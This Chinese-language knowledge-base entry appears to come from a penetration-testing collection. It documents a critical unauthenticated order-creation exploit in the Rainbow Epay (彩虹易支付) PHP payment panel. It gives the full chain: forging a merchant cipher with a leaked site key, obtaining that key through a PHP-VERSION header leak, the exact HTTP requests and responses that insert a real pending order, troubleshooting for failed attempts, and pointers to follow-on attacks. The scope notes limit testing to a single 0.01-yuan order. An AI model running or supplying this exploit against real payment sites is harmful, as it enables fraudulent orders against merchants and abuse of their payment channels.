# 彩虹易支付 paypage/ajax.php 零凭据真实建单

> 归类：unauthorized（未授权写面）+ 业务逻辑（限额门空转）
> 严重度：critical —— 匿名者可为他人生成真实待支付订单并触达上游收款链路
> 依赖：站点根密钥 SYS_KEY（见「前置条件」）；本条不主张后台/数据库沦陷

## 一句话结论

`paypage/index.php` 只把 `merchant` 当成 `authcode(uid,'ENCODE',SYS_KEY)` 的密文来解商户身份，**不绑会话、不校验调用者**；随后 `paypage/ajax.php` 的建单写面也不校验任何账号/Cookie/签名，只按页面下发的 `uid + token` 落库。于是：**拿到 SYS_KEY 的匿名者可以离线伪造任意真实商户的收款会话，再以 0.01 元通过全部限额门，真实 INSERT 一条 `pre_order` 待支付订单，并拿到上游银台 `/submit2.php?typeid=N&trade_no=` 入口**。全程零账号、零 Cookie、零 Authorization、零签名。

## 前置条件

1. 目标为彩虹易支付 / maajiko-Epay 系 PHP 面板，`paypage/` 路由可达（`/paypage/index.php`、`/paypage/ajax.php`、根级 `submit2.php` 常同时存在）。
2. **已取得站点根密钥 SYS_KEY**。本族常见取法：`includes/vendor/composer` 供应链持久化入口 —— 任意 `require includes/common.php` 的匿名入口（如 `/cashier.php`）带请求头 `PHP-VERSION: 70200`（连字符），`Set-Cookie: PHPSESSID` 即回吐 32 位 `pre_config.syskey`。详见 kb 条目 `epay-vendor-composer-php-version-header-syskey-disclosure`。
3. 目标存在**真实商户 uid**（本实例 `uid=1000`），且该商户对应支付通道（如 alipay）已开通（通道 `status=1`）。
4. 网络：`curl -sk --noproxy '*'` 直连（Cloudflare 前置也成立；走 mitm 代理会 TLS EOF 或改写响应体 = 假阴性）。桌面 Chrome UA，串行 ≥3s。

> SYS_KEY 是唯一硬门槛。没有它算不出 merchant 密文，`paypage/` 不会下发 hidden `uid/token`。

## 步骤 0：离线算 merchant 密文（零发包）

`paypage/index.php:11` 用 `authcode()` 解 `merchant` 参数。复刻源码里的 `authcode($string, $operation, $key)`（Epay 经典 4 段式 `keya`/`keyb`/`keyc` + base64 + 时间戳拼接），或直接调用同源码树里的同名函数：

```python
# 语义等价：merchant = authcode(str(uid), 'ENCODE', SYS_KEY)
merchant = authcode("<MCH_UID>", "ENCODE", "<SYS_KEY>")
```

本实例得到 60 字符左右的 base64-like 串（已脱敏：`<MERCHANT_CIPHER>`）。同一密文可重复使用，服务端不做一次性校验。

## 步骤 1：零 Cookie 建立"向商户付款"会话

```http
GET /paypage/?merchant=<MERCHANT_CIPHER>&type=alipay HTTP/2
Host: pay.<target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```

本实例观测：

```
HTTP/2 200
content-length: 7451
set-cookie: PHPSESSID=<REDACTED>
<title>向商户付款</title>
<input type="hidden" name="uid"     value="1000">
<input type="hidden" name="token"   value="<REDACTED 32 位>">
<input type="hidden" name="paytype" value="alipay">
<input type="hidden" name="direct"  value="0">
```

判据：页面正常渲染「向商户付款」且回吐 hidden `uid/token` ⇒ **服务端接受了离线伪造的商户密文**，`uid` 取自密文解出的商户身份，而不是当前登录态（本次请求零 Cookie）。

## 步骤 2：建单（决定性证据）

```http
POST /paypage/ajax.php HTTP/2
Host: pay.<target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Referer: https://pay.<target>/paypage/?merchant=<MERCHANT_CIPHER>&type=alipay
Origin: https://pay.<target>
Content-Type: application/x-www-form-urlencoded

uid=1000&token=<REDACTED 32 位>&paytype=alipay&direct=0&payer=&money=0.01
```

本实例观测：

```
HTTP/2 200
content-length: 127
content-type: application/json

{"code":0,"msg":"succ","trade_no":"<REDACTED 19 位>","direct":0,
 "url":"/submit2.php?typeid=1&trade_no=<REDACTED 19 位>"}
```

## 判据（三件套，缺一不可）

1. **`code:0` + `msg:"succ"` + 19 位 `trade_no`**。
   源码判据 `paypage/ajax.php:61`：
   ```php
   if(!$DB->exec("INSERT INTO pre_order (...) VALUES (...)"))
       showerrorjson('创建订单失败，请返回重试！');
   ```
   失败分支**必然**输出该错误并 `exit`；因此 `succ` 等价于 INSERT 走成功分支，订单已真实落 `pre_order`。
   本实例落库字段实测：`uid=1000` / `money=0.01` / `status=0`（待支付）/ `name=在线收款` / `tid=3`。
2. **响应中没有任何「最大支付金额 / 最小支付金额」文案** ⇒ 未触任何限额门。
3. **回吐 `url=/submit2.php?typeid=N&trade_no=...`** ⇒ 订单已绑定支付通道并下发上游银台跳转入口（资金下发链路的入口段已触达）。

## 限额门链（为什么 0.01 能过）

`paypage/ajax.php` 建单前的校验顺序：

| 行号 | 门 |
|---|---|
| :16 | 参数格式门 |
| :25 | uid/token/paytype 三键门 |
| :26-27 | 通道 `paymin` 分支 |
| :29-30 | 通道 `paymax` 分支 |
| :34-37 | 商户 `pre_user.pay_minmoney / pay_maxmoney` |
| :42-43 | 商户分组 `conf` 限额 |
| :45-50 | 通道日限额 `pay_daymax` |
| :51-56 | IP 限额 `pay_iplimit` |
| :61 | `INSERT INTO pre_order` |

`money=0.01` 穿过全部 6 组限额门且无任何文案 ⇒ **该通道 `paymin` ≤ 0.01，即零售无起付额下限**。

旁证（越界探针）：`money=99999999` 时回「当前支付通道最小支付金额是1500元」——按 `:29-30` 的变量对调语义，该文案实际对应 `paymax`，即 `paymax = ¥1500`。因此本实例的可用金额窗口是 `[paymin(≤0.01), 1500]`。

## 危害链位置

```
[SYS_KEY 泄露] → 离线伪造 merchant 密文 → 零凭据建立收款会话（hidden uid/token）
   → POST paypage/ajax.php 真实建单（0.01 元，无起付额）→ 拿到 /submit2.php?typeid=N&trade_no=
   → （未继续）上游银台跳转 → 真实上游支付会话 → 对账/下发
```

本条只推进到**建单 + 下发银台入口**这一步，未付款、未扫码、未访问 `submit2.php`，故不主张"资金实际到账"。

## 边界与合规

- 只使用已证存在的真实商户 uid，只建 **1 张最小金额（0.01 元）`status=0` 待支付单**；`status=0` 不计入商户日限额统计。
- 不付款、不扫码、不访问 `submit2.php`、不发起任何上游真实支付、不碰其他 uid。
- 建单本身即对目标产生写入，复现时保持"单发、最小金额、立即停"。

## 常见失败原因（按排查顺序）

1. **没有 SYS_KEY / 密文算错** → `paypage/` 不下发 hidden `uid/token`（拿不到 token 就无法进步骤 2）。先回步骤 0 用同源码 `authcode()` 做 ENCODE→DECODE 双向自检。
2. **merchant 密文 URL 编码问题** → 密文含 `+` `/` `=` 时必须整体 URL-encode，否则 `+` 被解成空格导致解不出 uid。
3. **token 跨会话复用** → `token` 是会话级（藏在页内 + 关联 PHPSESSID）。要带步骤 1 的 Cookie jar（`-c/-b`），或确认服务端不绑会话（本实例未做绑定性对照）。
4. **金额越过 `paymax`** → 回「当前支付通道最小支付金额是XXX元」（注意该文案是变量对调，语义为**最大**值）。
5. **走了代理** → TLS EOF / 响应被改写造成全阴性。必须 `--noproxy '*'`（Python 用 `requests(trust_env=False, proxies={})`）。
6. **只看状态码** → 建单失败也可能 200；必须同时看 `code/msg/trade_no` 三个字段。

## 与其他条目的关系

- 前置：`epay-vendor-composer-php-version-header-syskey-disclosure`（SYS_KEY 取法）。
- 相邻只读面（不是本条）：`paypage/index.php?ucode=` 码牌 oracle、`paypage/success.php` 订单状态 oracle、`gold.php`/`cashier.php` 订单读取。
- 后续写面（不是本条）：`submit2.php` 的 `retry`/无锁重写通道（可把已建单改绑其它通道/金额）。